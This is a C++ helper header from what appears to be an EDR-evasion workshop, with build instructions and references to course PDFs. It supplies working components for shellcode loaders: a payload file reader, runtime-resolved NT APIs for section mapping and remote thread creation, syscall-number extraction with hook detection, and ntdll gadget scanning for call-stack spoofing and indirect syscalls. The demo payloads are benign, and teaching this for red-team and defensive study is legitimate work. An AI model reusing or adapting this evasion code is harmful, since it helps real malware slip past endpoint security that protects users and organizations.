// ===========================================================================
// common.h — shared helpers for the Part 2 / Part 3 workshop loaders.
//
// (EDR Evasion Techniques Workshop — educational / authorized lab use only.)
//
// Contents:
//   * x64 build guard — kills the classic mistakes from the x86 Developer
//     Prompt (no CONTEXT.Rip in x86, x64 shellcode crashes in an x86 process)
//   * ReadPayload — loads calc.bin / message.bin / calcdebug.bin
//   * self-contained NT definitions, resolved at runtime (no WDK ntdll.lib)
//       NtCreateSection, NtMapViewOfSection, NtCreateThreadEx
//   * ResolveSSN / CheckStubSSNs — reads the real syscall numbers out of YOUR
//       ntdll and warns when the hardcoded SSNs in asm/spoof.asm are wrong
//   * FindGadgets — scans ntdll .text for the two gadgets used in Part 3:
//       "call r12"     (41 FF D4)  -> fake return address (stack spoofing)
//       "syscall; ret" (0F 05 C3)  -> indirect-syscall jump target
//   * extern "C" declarations for asm/spoof.asm (Patch + the syscall stubs)
//
// NOTE: do NOT include <winternl.h> together with this header — the NT types
// below are deliberately self-contained.
// ===========================================================================
#pragma once

#ifndef _WIN64
#error "Build as x64 only. Open the 'x64 Native Tools Command Prompt for VS 2022' and rebuild."
#endif

#include <windows.h>

#include <cstdint>
#include <cstring>
#include <fstream>
#include <iostream>
#include <string>
#include <vector>

// ---------------------------------------------------------------------------
// Payload loader (calc.bin / message.bin / calcdebug.bin)
// ---------------------------------------------------------------------------
inline bool ReadPayload(const char* pszPath, std::vector<BYTE>& payload) {
    std::ifstream file(pszPath, std::ios::binary | std::ios::ate);
    if (!file.is_open()) {
        std::cerr << "[-] Cannot open payload '" << pszPath << "'\n";
        return false;
    }
    std::streamoff sSize = file.tellg();
    if (sSize <= 0) {
        std::cerr << "[-] Payload '" << pszPath << "' is empty\n";
        return false;
    }
    payload.resize(static_cast<size_t>(sSize));
    file.seekg(0, std::ios::beg);
    if (!file.read(reinterpret_cast<char*>(payload.data()), sSize)) {
        std::cerr << "[-] Failed to read payload '" << pszPath << "'\n";
        return false;
    }
    std::cout << "[+] Read " << payload.size() << " bytes from '" << pszPath << "'\n";
    return true;
}

// ---------------------------------------------------------------------------
// Minimal NT definitions (self-contained; do not include <winternl.h>)
// ---------------------------------------------------------------------------
#ifndef _NTDEF_
typedef LONG NTSTATUS;
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef enum _SECTION_INHERIT { ViewShare = 1, ViewUnmap = 2 } SECTION_INHERIT;

// Object-attribute parameters are typed PVOID because we only ever pass NULL.
typedef NTSTATUS(NTAPI* fnNtCreateSection)(
    PHANDLE pSectionHandle, ACCESS_MASK desiredAccess, PVOID objectAttributes,
    PLARGE_INTEGER maximumSize, ULONG sectionPageProtection,
    ULONG allocationAttributes, HANDLE hFile);

typedef NTSTATUS(NTAPI* fnNtMapViewOfSection)(
    HANDLE hSection, HANDLE hProcess, PVOID* pBaseAddress, ULONG_PTR zeroBits,
    SIZE_T commitSize, PLARGE_INTEGER sectionOffset, PSIZE_T pViewSize,
    SECTION_INHERIT inheritDisposition, ULONG allocationType,
    ULONG win32Protect);

typedef NTSTATUS(NTAPI* fnNtCreateThreadEx)(
    PHANDLE pThreadHandle, ACCESS_MASK desiredAccess, PVOID objectAttributes,
    HANDLE hProcess, LPTHREAD_START_ROUTINE startRoutine, PVOID argument,
    ULONG createFlags, SIZE_T zeroBits, SIZE_T stackSize,
    SIZE_T maximumStackSize, PVOID attributeList);

template <typename T>
inline T ResolveNtApi(const char* pszName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        std::cerr << "[-] ntdll.dll is not loaded\n";
        return nullptr;
    }
    T pFn = reinterpret_cast<T>(GetProcAddress(hNtdll, pszName));
    if (!pFn) {
        std::cerr << "[-] Failed to resolve " << pszName << " (GetLastError "
                  << GetLastError() << ")\n";
    } else {
        std::cout << "[+] Resolved " << pszName << " 0x" << std::hex
                  << reinterpret_cast<UINT_PTR>(pFn) << std::dec << "\n";
    }
    return pFn;
}

// ---------------------------------------------------------------------------
// SSN helper (Part 3). Syscall numbers are build-specific; the stubs in
// asm/spoof.asm hardcode 0x18 / 0x50 (Win10/11). This reads the real value
// from your ntdll so the 3.x loaders can warn on a mismatch.
// Prologue checked: 4C 8B D1 (mov r10, rcx) | B8 imm32 (mov eax, SSN)
// ---------------------------------------------------------------------------
inline DWORD ResolveSSN(const char* pszNtFunction) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return 0;
    FARPROC pFn = GetProcAddress(hNtdll, pszNtFunction);
    if (!pFn) return 0;
    const BYTE* p = reinterpret_cast<const BYTE*>(pFn);
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8) {
        return *reinterpret_cast<const DWORD*>(p + 4);
    }
    return 0;  // unexpected prologue (hooked or different layout)
}

inline void CheckStubSSNs() {
    struct SSN { const char* name; DWORD stub; };
    const SSN kSSNs[] = {
        { "NtAllocateVirtualMemory", 0x18 },
        { "NtProtectVirtualMemory",  0x50 },
    };
    for (const SSN& s : kSSNs) {
        DWORD ssn = ResolveSSN(s.name);
        if (ssn == 0) {
            std::cout << "[!] Could not read SSN of " << s.name
                      << " (unexpected prologue - ntdll hooked?)\n";
            continue;
        }
        std::cout << "[+] SSN(" << s.name << ") = 0x" << std::hex << ssn
                  << std::dec << "\n";
        if (ssn != s.stub) {
            std::cout << "[!] Mismatch: asm/spoof.asm hardcodes 0x" << std::hex
                      << s.stub << " - edit 'mov eax, XXh' inside "
                      << "NtAllocateVirtualMemoryStub / NtProtectVirtualMemoryStub "
                      << "and rebuild.\n" << std::dec;
        }
    }
}

// ---------------------------------------------------------------------------
// Gadget discovery (Part 3). Both gadgets are borrowed from ntdll .text:
//   pGadget        : "call r12" (41 FF D4) - the FAKE return address; r12 is
//                    loaded with the Fixup label inside Patch().
//   pSyscallGadget : "syscall; ret" (0F 05 C3) - the JMP target of the
//                    indirect-syscall stubs.
// ---------------------------------------------------------------------------
struct SPOOF_CONTEXT {
    PVOID pGadget;
    PVOID pSyscallGadget;
    BOOL  bReady;
};

inline PVOID FindPattern(PBYTE pRegion, SIZE_T sRegion,
                         const BYTE* pPattern, SIZE_T sPattern) {
    if (!pRegion || sRegion < sPattern) return nullptr;
    for (SIZE_T i = 0; i <= sRegion - sPattern; ++i) {
        SIZE_T j = 0;
        while (j < sPattern && pRegion[i + j] == pPattern[j]) ++j;
        if (j == sPattern) return pRegion + i;
    }
    return nullptr;
}

// Debug aid: name the ntdll export that contains an address (on the workshop
// author's build the call-r12 gadget lands inside ntdll!qsort - PDF 3.1.5).
inline const char* NtdllContainingExport(const void* pAddress) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return "?";
    auto pDos = reinterpret_cast<PIMAGE_DOS_HEADER>(hNtdll);
    auto pNt = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        reinterpret_cast<PBYTE>(hNtdll) + pDos->e_lfanew);
    DWORD edRva  = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD edSize = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!edRva || !edSize) return "?";
    auto pExportDir = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(
        reinterpret_cast<PBYTE>(hNtdll) + edRva);
    auto pFunctions = reinterpret_cast<DWORD*>(
        reinterpret_cast<PBYTE>(hNtdll) + pExportDir->AddressOfFunctions);
    auto pNames = reinterpret_cast<DWORD*>(
        reinterpret_cast<PBYTE>(hNtdll) + pExportDir->AddressOfNames);
    auto pOrdinals = reinterpret_cast<WORD*>(
        reinterpret_cast<PBYTE>(hNtdll) + pExportDir->AddressOfNameOrdinals);

    DWORD rvaTarget = static_cast<DWORD>(
        reinterpret_cast<UINT_PTR>(pAddress) - reinterpret_cast<UINT_PTR>(hNtdll));
    const char* pszBest = "?";
    DWORD rvaBest = 0;
    for (DWORD i = 0; i < pExportDir->NumberOfNames; ++i) {
        DWORD rva = pFunctions[pOrdinals[i]];
        if (rva >= edRva && rva < edRva + edSize) continue;  // forwarded export
        if (rva <= rvaTarget && rva >= rvaBest) {
            rvaBest = rva;
            pszBest = reinterpret_cast<const char*>(
                reinterpret_cast<PBYTE>(hNtdll) + pNames[i]);
        }
    }
    return pszBest;
}

inline BOOL FindGadgets(SPOOF_CONTEXT* pCtx) {
    pCtx->pGadget = nullptr;
    pCtx->pSyscallGadget = nullptr;
    pCtx->bReady = FALSE;

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        std::cerr << "[-] ntdll.dll is not loaded\n";
        return FALSE;
    }
    auto pDos = reinterpret_cast<PIMAGE_DOS_HEADER>(hNtdll);
    auto pNt = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        reinterpret_cast<PBYTE>(hNtdll) + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSection = IMAGE_FIRST_SECTION(pNt);
    PBYTE pText = nullptr;
    SIZE_T sText = 0;
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; ++i) {
        if (std::strncmp(reinterpret_cast<const char*>(pSection[i].Name),
                         ".text", 5) == 0) {
            pText = reinterpret_cast<PBYTE>(hNtdll) + pSection[i].VirtualAddress;
            sText = pSection[i].Misc.VirtualSize;
            break;
        }
    }
    if (!pText) {
        std::cerr << "[-] Could not locate ntdll .text section\n";
        return FALSE;
    }
    std::cout << "[+] ntdll .text at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pText) << " (" << std::dec
              << sText << " bytes)\n";

    static const BYTE kCallR12[]    = { 0x41, 0xFF, 0xD4 };  // call r12
    static const BYTE kSyscallRet[] = { 0x0F, 0x05, 0xC3 };  // syscall; ret

    pCtx->pGadget        = FindPattern(pText, sText, kCallR12, sizeof(kCallR12));
    pCtx->pSyscallGadget = FindPattern(pText, sText, kSyscallRet, sizeof(kSyscallRet));
    if (!pCtx->pGadget || !pCtx->pSyscallGadget) {
        std::cerr << "[-] Gadget not found in ntdll .text\n";
        return FALSE;
    }
    UINT_PTR uBase = reinterpret_cast<UINT_PTR>(hNtdll);
    std::cout << "[+] call-r12 gadget     0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pCtx->pGadget) << " (ntdll+0x"
              << reinterpret_cast<UINT_PTR>(pCtx->pGadget) - uBase << ", inside ntdll!"
              << NtdllContainingExport(pCtx->pGadget) << ")\n" << std::dec;
    std::cout << "[+] syscall;ret gadget  0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pCtx->pSyscallGadget) << " (ntdll+0x"
              << reinterpret_cast<UINT_PTR>(pCtx->pSyscallGadget) - uBase
              << ", inside ntdll!" << NtdllContainingExport(pCtx->pSyscallGadget)
              << ")\n" << std::dec;
    std::cout << "[i] WinDbg hint (PDF 3.2.3): bp ntdll+0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pCtx->pSyscallGadget) - uBase
              << std::dec << "   (author's build showed ntdll!NpClose+0x12)\n";
    pCtx->bReady = TRUE;
    return TRUE;
}

// ---------------------------------------------------------------------------
// asm/spoof.asm (assembled by ml64). Link spoof.obj into the 3.x loaders:
//   ml64 /c asm\spoof.asm
//   cl /EHsc /W4 3_1_stack_spoofing.cpp spoof.obj /Fe:3_1_stack_spoofing.exe
//
// UINT_PTR Patch(PVOID pTarget, UINT_PTR uArgCount, PVOID pGadget, ...)
//   pTarget  : function (or syscall stub) to invoke. Returns the target's own
//              return value (BOOL / NTSTATUS) — Fixup preserves rax.
//   uArgCount: number of REAL arguments that follow pGadget (4..11).
//   pGadget  : ntdll "call r12" gadget — the target "returns" into it, and the
//              gadget calls the Fixup label, restoring registers and stack.
//   args...  : the real arguments. arg1..arg4 travel via r9->rcx/rdx/r8/r9;
//              arg5+ are copied into the target's stack slots.
//              For indirect syscalls, pass the syscall;ret gadget as ONE EXTRA
//              last argument (the stubs read it from their own stack slot).
// ---------------------------------------------------------------------------
extern "C" UINT_PTR Patch(PVOID pTargetFunction, UINT_PTR uArgCount,
                          PVOID pGadget, ...);
extern "C" void NtAllocateVirtualMemoryStub(void);
extern "C" void NtProtectVirtualMemoryStub(void);
